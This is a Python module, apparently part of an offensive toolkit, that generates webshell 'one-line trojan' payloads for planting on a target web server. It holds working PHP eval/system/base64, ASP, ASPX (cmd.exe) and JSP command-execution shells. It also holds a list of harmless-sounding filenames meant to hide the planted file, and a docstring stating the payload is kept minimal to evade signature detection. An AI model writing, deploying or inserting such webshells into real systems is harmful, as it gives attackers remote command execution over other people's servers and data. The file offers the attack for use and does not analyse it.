"""shell.py - WebShell 一句话木马（服务端落地文件）

部署到目标 Web 服务器后，通过 HTTP 参数接收命令并执行。
支持三种接入协议（由客户端 connector 对应发送）：

  - eval   : PHP  eval($_POST['c'])
  - system : 直接 system($_POST['c'])
  - base64 : base64_decode + eval

本文件是"落地载荷"，真正执行逻辑极简，避免被特征检测。
"""
from __future__ import annotations

# ---------------------------------------------------------------------------
# PHP 版本（部署到目标）
# ---------------------------------------------------------------------------
PHP_EVAL = """<?php @eval($_POST['c']);?>"""

PHP_SYSTEM = """<?php @system($_POST['c']);?>"""

PHP_BASE64 = """<?php @eval(base64_decode($_POST['c']));?>"""

PHP_ASP = """<%eval request("c")%>"""

PHP_ASPNET = """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    string c = Request["c"];
    if (c != null) {
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.Arguments = "/c " + c;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.UseShellExecute = false;
        p.Start();
        Response.Write(p.StandardOutput.ReadToEnd());
    }
}
</script>"""

PHP_JSP = """<% if (request.getParameter("c") != null) {
    java.lang.Runtime.getRuntime().exec(request.getParameter("c"));
} %>"""

# 常见命名规避
FILENAMES = [
    "index.php", "config.php", "cache.php", "upload.php",
    "avatar.php", "plugin.php", "theme.php", "tmp.php",
    "logo.php", "lang.php", "license.php", "about.php",
]


def generate(shell_type: str = "eval") -> str:
    """返回指定类型的一句话 payload。"""
    mapping = {
        "eval": PHP_EVAL,
        "system": PHP_SYSTEM,
        "base64": PHP_BASE64,
        "asp": PHP_ASP,
        "aspx": PHP_ASPNET,
        "jsp": PHP_JSP,
    }
    return mapping.get(shell_type, PHP_EVAL)
